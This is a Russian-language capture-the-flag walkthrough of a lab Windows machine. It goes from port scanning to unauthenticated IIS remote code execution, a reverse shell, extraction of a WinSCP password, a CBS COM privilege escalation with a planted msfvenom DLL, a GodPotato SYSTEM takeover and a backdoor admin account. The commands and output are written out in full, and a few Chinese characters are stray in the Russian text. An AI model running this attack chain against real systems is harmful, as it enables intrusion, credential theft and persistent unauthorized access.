Шаг 1 — Разведка портов

bash



nmap -sV -sC -p 80,443,3389,5985 10.129.246.5



text



PORT     STATE    SERVICE       VERSION

80/tcp   filtered http

443/tcp  open     ssl/https?

3389/tcp open     ms-wbt-server Microsoft Terminal Services

5985/tcp filtered wsman



Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows



Вывод: 80 и 5985 отфильтрованы — HTTP и WinRM исключены. Остаются 443 (IIS) и 3389 (RDP). RDP без учётных данных бесполезен, значит основной вектор — 443.

Шаг 2 — Идентификация веб-сервиса

bash



curl -Ik https://10.129.246.5



text



HTTP/2 200

server: Microsoft-IIS/10.0

x-aspnet-version: 4.0.30319

x-powered-by: ASP.NET



Вывод: IIS 10.0 + classic ASP.NET 4.0.30319. Эта комбинация попадает в зону поражения CVE-2026-142748 (NemesIIS) — неаутентифицированное RCE.



Шаг 3 — Weaponization (Вооружение)



Порт 443 → IIS/ASP.NET → CVE-2026-142748 → nemesiis\_rce.py



Вывод: цепочка обоснована. Выбран PoC nemesiis\_rce.py, который использует три гаджета уязвимости (LegacyNormalizePath, aspnet\_filter, VBCodeGenerator).

Шаг 4 — Delivery (Доставка)



Отправка HTTP-запроса с payload через заголовок X-Cmd на порт 443.



Почему через заголовок: URL-сегмент ограничен 255 символами, заголовок — до \~16 КБ, что позволяет передавать команды с пробелами, слешами и кавычками.

Шаг 5 — Первоначальный доступ (Initial Access)

bash



python3 nemesiis\_rce.py --host https://10.129.246.5:443 --header-cmd --cmd "cmd /c dir C:\\Users\\svc\_web"



text



\[\*] HTTP/1.1 200 OK (uniq=oRWZLp)

\[\*] matched candidate 4/46 -- next time skip the sweep:

&#x20;   --winsxs x86\_netfx4-aspnet\_webadmin\_b03f5f7f11d50a3a\_4.0.15912.0\_none\_f151494915932ca3

\[\*] --- command output ---

&#x20;Directory of C:\\Users\\svc\_web



Вывод: PoC перебрал 46 WinSxS-кандидатов и нашёл рабочий. Команда выполнена от имени DARKTRUST\\svc\_web. RCE без учётных данных подтверждён.



Шаг 6 — Exploitation (Эксплуатация)

bash



python3 nemesiis\_rce.py --host https://10.129.246.5:443 --header-cmd --cmd "cmd /c whoami /priv"



text



SeChangeNotifyPrivilege       Bypass traverse checking       Enabled

SeIncreaseWorkingSetPrivilege Increase a process working set Disabled



Вывод: у svc\_web нет SeImpersonatePrivilege — GodPotato и семейство Potato из этого контекста невозможны. Нужна смена контекста.

Шаг 7 — Actions on Objectives (Действия на цели): user.txt

bash



python3 nemesiis\_rce.py --host https://10.129.246.5:443 --header-cmd --cmd "cmd /c type C:\\Users\\svc\_web\\Desktop\\user.txt"



text



bd5639795914021aa00ee15d54075625



Вывод: первый флаг получен, RCE работает стабильно.







Шаг 8 — Command \& Control: интерактивная оболочка



Kali (прослушивание):

bash



rlwrap nc -lvnp 4444



Kali (второй терминал):

bash



python3 nemesiis\_exec.py --target https://10.129.246.5:443 --reverse 10.10.16.246:4444



text



\[+] VULNERABLE  host=DARKTRUST

\[\*] spawn: HTTP/1.1 500 Internal Server Error - the payload is detached, waiting for the callback



Kali (получено):

text



connect to \[10.10.16.246] from (UNKNOWN) \[10.129.246.5] 52781

Microsoft Windows \[Version 10.0.26100.33296]

C:\\Windows\\System32>



Вывод: 500 — штатное поведение (payload выполнился, страница достигла ожидаемого исключения). Получена интерактивная оболочка от svc\_web.

Шаг 9 — Поиск учётных данных

cmd



findstr /si /m "password" C:\\\*.txt C:\\\*.ini C:\\\*.config C:\\\*.xml



text



C:\\Program Files\\WinSCP\\WinSCP.ini



Вывод: найден файл конфигурации WinSCP. WinSCP хранит пароли в обфусцированном (обратимом) виде.

Шаг 10 — Извлечение WinSCP.ini



На цели (PowerShell):

powershell



\[Convert]::ToBase64String(\[IO.File]::ReadAllBytes("C:\\Program Files\\WinSCP\\WinSCP.ini"))



На Kali:

bash



echo "<base64-строка>" | base64 -d > WinSCP.ini



Вывод: файл передан без установки дополнительных инструментов на цели.





Шаг 11 — Расшифровка учётных данных

bash



WinSCPPasswdExtractor --path WinSCP.ini



text



=====Sessions\\sarah@dc.darktrust.htb=====

HostName: dc.darktrust.htb

UserName: sarah

Password: eHZGymcLkQnN7!



Вывод: получен пароль sarah. Учётная запись входит в Remote Desktop Users, что даёт токен INTERACTIVE.

Шаг 12 — RDP-вход как sarah

bash



xfreerdp /v:10.129.246.5 /u:sarah /p:'eHZGymcLkQnN7!' /d:DARKTRUST /cert:ignore



Проверка контекста:

cmd



whoami /all



text



NT AUTHORITY\\INTERACTIVE               Well-known group S-1-5-4

NT AUTHORITY\\REMOTE INTERACTIVE LOGON  Well-known group S-1-5-14

BUILTIN\\Remote Desktop Users           Alias            S-1-5-32-555



Вывод: sarah — обычный пользователь с INTERACTIVE. Это обязательное условие для CVE-2026-88235 (TrustFall). SeImpersonatePrivilege отсутствует.

Шаг 13 — Проверка CVE-2026-88235 (TrustFall)



Kali:

bash



wget https://github.com/araizcorp/CVE-2026-88235-DAEDALUS-CBS/raw/main/build/daedalus\_cbs.exe

python3 -m http.server 8000



Цель (RDP-сессия sarah):

powershell



Invoke-WebRequest -Uri "http://10.10.16.246:8000/daedalus\_cbs.exe" -OutFile "C:\\Users\\sarah\\Desktop\\daedalus\_cbs.exe"



cmd



.\\daedalus\_cbs.exe check



text



INTERACTIVE token:                         yes

CoInitializeEx                               0x00000000

CoInitializeSecurity                         0x00000000

CoCreateInstance(ICbsSession9)               0x00000000

ICbsSession9::Initialize                     0x00000000

CreateExternalTransformerExecutor            0x00000000

\[VULNERABLE] Low-privilege INTERACTIVE caller obtained the privileged executor.



Вывод: все этапы вернули 0x00000000. sarah может активировать CBS COM и получить доступ к привилегированному executor от имени TrustedInstaller.





Шаг 14 — Привилегированное копирование DLL



Kali (генерация payload):

bash



msfvenom -p windows/x64/shell\_reverse\_tcp LHOST=10.10.16.246 LPORT=4444 -f dll -o tzres.dll



Цель (RDP-сессия sarah):

powershell



Invoke-WebRequest -Uri "http://10.10.16.246:8000/tzres.dll" -OutFile "C:\\Users\\sarah\\Desktop\\tzres.dll"



cmd



.\\daedalus\_cbs.exe copy --src C:\\Users\\sarah\\Desktop\\tzres.dll --dst C:\\Windows\\System32\\wbem\\tzres.dll



text



Executor::Install                            0x00000000

Executor::Commit                             0x00000000

\[\*] COPY DATA SUCCESS

target-exists: yes



Вывод: DLL привилегированно скопирован в wbem\\ от имени TrustedInstaller (SYSTEM).

Шаг 15 — Обратный вызов NETWORK SERVICE



Kali:

bash



rlwrap nc -lvnp 4444



Цель (RDP-сессия sarah):

cmd



systeminfo



Kali (получено):

text



connect to \[10.10.16.246] from (UNKNOWN) \[10.129.246.5] 52781

Microsoft Windows \[Version 10.0.26100.33296]

C:\\Windows\\System32>



Вывод: systeminfo загрузил tzres.dll из wbem\\ и инициировал обратный вызов от NT AUTHORITY\\NETWORK SERVICE. Важно: первая попытка с именем payload.dll не сработала — WMI ищет конкретные имена DLL, поэтому файл нужно было переименовать в tzres.dll.





Шаг 16 — Захват SYSTEM через GodPotato



В оболочке NETWORK SERVICE:

cmd



whoami /priv



text



SeImpersonatePrivilege        Impersonate a client after authentication Enabled



Kali:

bash



wget https://github.com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe

python3 -m http.server 8000



Цель (оболочка NETWORK SERVICE):

cmd



certutil.exe -urlcache -split -f "http://10.10.16.246:8000/GodPotato-NET4.exe" C:\\Users\\Public\\gp.exe

dir C:\\Users\\Public\\gp.exe



text



12/12/2026  05:49 AM            57,344 gp.exe



cmd



C:\\Users\\Public\\gp.exe -cmd "cmd /c whoami"



text



\[\*] Start Search System Token

\[\*] PID : 436 Token:0x732  User: NT AUTHORITY\\SYSTEM ImpersonationLevel: Impersonation

\[\*] Find System Token : True

\[\*] CurrentUser: NT AUTHORITY\\SYSTEM

\[\*] process start with pid 2976

nt authority\\system



Вывод: GodPotato захватил SYSTEM-токен и выполнил команду от имени NT AUTHORITY\\SYSTEM. Важно: интерактивная оболочка осталась от NETWORK SERVICE, но команды через -cmd выполняются от SYSTEM.

Шаг 17 — Чтение root.txt

cmd



C:\\Users\\Public\\gp.exe -cmd "cmd /c type C:\\Users\\Administrator\\Desktop\\root.txt"



text



138c87f8d15c145a08a5db2d7511e55f



Шаг 18 — Создание持久 учётной записи администратора

cmd



C:\\Users\\Public\\gp.exe -cmd "cmd /c net user hacker P@ssw0rd123! /add \&\& net localgroup administrators hacker /add"



text



The command completed successfully.

The command completed successfully.



Вывод: создана учётная запись hacker с правами локального администратора. Это обеспечивает持久 доступ и возможность чтения любого пользовательского профиля.

Шаг 19 — RDP-вход как hacker

bash



xfreerdp /v:10.129.246.5 /u:hacker /p:'P@ssw0rd123!' /d:DARKTRUST /cert:ignore



В RDP-сессии:

powershell



cd C:\\Users\\Administrator\\Desktop\\

cat .\\root.txt



text



138c87f8d15c145a08a5db2d7511e55f



Вывод: подтверждён полный контроль над системой. Созданная учётная запись позволяет входить на машину в любое время и получать доступ к любому пользовательскому профилю (Administrator, sarah, svc\_web).

Итоговые флаги

Флаг	Значение

user.txt	bd5639795914021aa00ee15d54075625

root.txt	138c87f8d15c145a08a5db2d7511e55f



Выводы



&#x20;   CVE-2026-142748 — устаревшая конфигурация ASP.NET (targetFramework 4.5, UseLegacyPathHandling=True) позволила неаутентифицированное RCE.



&#x20;   WinSCP.ini — хранение учётных данных в обфусцированном виде позволило получить пароль sarah.



&#x20;   CVE-2026-88235 — отсутствие патча позволило низкопривилегированному пользователю с INTERACTIVE получить привилегированную запись файлов.



&#x20;   SeImpersonatePrivilege у NETWORK SERVICE — позволило GodPotato захватить SYSTEM.





